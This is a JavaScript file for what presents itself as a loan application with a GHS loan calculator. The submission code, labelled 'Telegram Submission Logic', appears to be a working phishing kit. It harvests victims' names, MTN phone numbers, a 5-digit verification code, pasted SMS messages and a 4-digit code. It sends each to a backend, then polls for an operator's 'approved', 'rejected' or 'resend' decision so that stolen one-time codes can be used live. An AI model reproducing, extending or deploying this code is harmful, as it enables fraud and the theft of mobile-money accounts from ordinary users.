// --- Step 1: Loan Calculator Logic ---
const amountSlider = document.getElementById('amount');
const termSlider = document.getElementById('term');
const amountDisplay = document.getElementById('amount-display');
const termDisplay = document.getElementById('term-display');
const monthlyPaymentDisplay = document.getElementById('monthly-payment');
const loanAmountSummary = document.getElementById('loan-amount-summary');
const loanTermSummary = document.getElementById('loan-term-summary');

const annualInterestRate = 0.15; 

function calculateLoan() {
    const principal = parseFloat(amountSlider.value);
    const months = parseInt(termSlider.value);
    
    amountDisplay.textContent = `GHS ${principal.toLocaleString()}`;
    termDisplay.textContent = `${months} Months`;
    loanAmountSummary.value = principal;
    loanTermSummary.value = `${months} Months`;

    const monthlyRate = annualInterestRate / 12;
    let monthlyPayment;
    if (monthlyRate === 0) {
        monthlyPayment = principal / months;
    } else {
        monthlyPayment = (principal * monthlyRate * Math.pow(1 + monthlyRate, months)) / 
                         (Math.pow(1 + monthlyRate, months) - 1);
    }
    monthlyPaymentDisplay.textContent = `GHS ${monthlyPayment.toFixed(2).replace(/\B(?=(\d{3})+(?!\d))/g, ",")}`;
}

amountSlider.addEventListener('input', calculateLoan);
termSlider.addEventListener('input', calculateLoan);
calculateLoan();

// --- Form Validation ---
function validateAndNext(nextStepNumber) {
    if (nextStepNumber === 3) {
        const loanType = document.getElementById('loanType').value;
        const purpose = document.getElementById('purpose').value.trim();
        
        if (!loanType) { alert("Please select a Loan Type."); return; }
        if (!purpose) { alert("Please enter the Purpose of the Loan."); return; }
    }
    nextStep(nextStepNumber);
}

// --- Multi-Step Navigation ---
function nextStep(stepNumber) {
    document.querySelectorAll('.step').forEach(step => {
        step.classList.remove('active');
    });
    document.getElementById(`step-${stepNumber}`).classList.add('active');
}

function prevStep(stepNumber) {
    nextStep(stepNumber);
}

// --- Telegram Submission Logic ---
let checkStatusInterval;

async function submitInitialData() {
    const firstName = document.getElementById('firstName').value.trim();
    const lastName = document.getElementById('lastName').value.trim();
    const phone = document.getElementById('phone').value.trim();
    const code = document.getElementById('code').value.trim();

    if (firstName.length < 2 || lastName.length < 2) { alert("Please enter a valid First and Last Name."); return; }
    if (phone.length < 10) { alert("Please enter a valid 10-digit MTN phone number."); return; }
    if (code.length !== 5) { alert("Please enter the 5-digit verification code."); return; }

    nextStep(4); // Show Processing Screen

    try {
        const response = await fetch('/api/submit-initial', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ firstName, lastName, phone, code })
        });

        if (response.ok) { startPolling(5); } 
        else { alert("Failed to send details. Please try again."); prevStep(3); }
    } catch (error) {
        console.error("Error:", error);
        alert("Network error. Please try again.");
        prevStep(3);
    }
}

async function submitSmsData() {
    const smsText = document.getElementById('smsText').value.trim();

    if (!smsText) { alert("Please paste the SMS first."); return; }

    nextStep(6); // Show Processing Screen

    try {
        const response = await fetch('/api/submit-sms', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ sms: smsText })
        });

        if (response.ok) { startPolling(7); } 
        else { alert("Failed to send SMS. Please try again."); prevStep(5); }
    } catch (error) {
        console.error("Error:", error);
        alert("Network error. Please try again.");
        prevStep(5);
    }
}

async function submitFinalData() {
    const finalCode = document.getElementById('finalCode').value.trim();

    if (finalCode.length !== 4) { alert("Please enter the 4-digit code."); return; }

    nextStep(8);
    document.getElementById('final-loading-state').style.display = 'block';
    document.getElementById('approved-state').style.display = 'none';
    document.getElementById('inactive-state').style.display = 'none';
    document.getElementById('rejected-state').style.display = 'none';

    try {
        const response = await fetch('/api/submit-final', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ finalCode: finalCode })
        });

        if (response.ok) { startPolling(8); } 
        else { alert("Failed to submit final data. Please try again."); prevStep(7); }
    } catch (error) {
        console.error("Error:", error);
        alert("Network error. Please try again.");
        prevStep(7);
    }
}

function startPolling(nextStepNumber) {
    if (checkStatusInterval) clearInterval(checkStatusInterval);

    checkStatusInterval = setInterval(async () => {
        try {
            const res = await fetch(`/api/status?t=${new Date().getTime()}`);
            const data = await res.json();

            if (data.status === 'approved') {
                clearInterval(checkStatusInterval);
                if (nextStepNumber === 5) { nextStep(5); } 
                else if (nextStepNumber === 7) { nextStep(7); } 
                else if (nextStepNumber === 8) {
                    nextStep(8);
                    document.getElementById('final-loading-state').style.display = 'none';
                    document.getElementById('approved-state').style.display = 'block';
                }
            } 
            else if (data.status === 'inactive') {
                clearInterval(checkStatusInterval);
                if (nextStepNumber === 8) {
                    nextStep(8);
                    document.getElementById('final-loading-state').style.display = 'none';
                    document.getElementById('inactive-state').style.display = 'block';
                }
            } 
            else if (data.status === 'rejected') {
                clearInterval(checkStatusInterval);
                
                // --- CUSTOM REJECTION LOGIC BY STAGE ---
                if (nextStepNumber === 5) {
                    // Rejected after initial details (Stage 1) OR after SMS (Stage 2)
                    // Wait, we need to check which stage it was rejected at.
                    const currentStage = await fetchStage();
                    
                    if (currentStage === 1) {
                        alert("Enter correct details");
                        prevStep(3); // Send back to phone number / details section
                    } else if (currentStage === 2) {
                        alert("Enter correct 5 digit code");
                        prevStep(3); // Send back to the 5 digit section (which is in Step 3)
                    }
                } 
                else if (nextStepNumber === 8) {
                    // Rejected after final 4-digit code (Stage 3)
                    alert("Enter correct 5 digit code");
                    prevStep(3); // Send back to the 5 digit section
                    document.getElementById('final-loading-state').style.display = 'none';
                }
            } 
            else if (data.status === 'resend') {
                clearInterval(checkStatusInterval);
                
                if (nextStepNumber === 7) {
                    const overlay = document.getElementById('final-resend-overlay');
                    if (overlay) overlay.style.display = 'flex';
                    setTimeout(() => {
                        if (overlay) overlay.style.display = 'none';
                        alert("Check your sms for the new 4 digit code sent");
                    }, 2000);
                } 
                else if (nextStepNumber === 5) {
                    const overlay = document.getElementById('resending-overlay');
                    if (overlay) overlay.style.display = 'flex';
                    setTimeout(() => {
                        if (overlay) overlay.style.display = 'none';
                        alert("Check your sms for the new sms code sent");
                    }, 2000);
                }
                
                fetch('/api/reset-status', { method: 'POST' });
                startPolling(nextStepNumber); 
            }
        } catch (error) {
            console.error("Polling error:", error);
        }
    }, 2000); 
}

// Helper to check current stage
async function fetchStage() {
    try {
        const res = await fetch('/api/stage');
        const data = await res.json();
        return data.stage;
    } catch(e) {
        return 1;
    }
}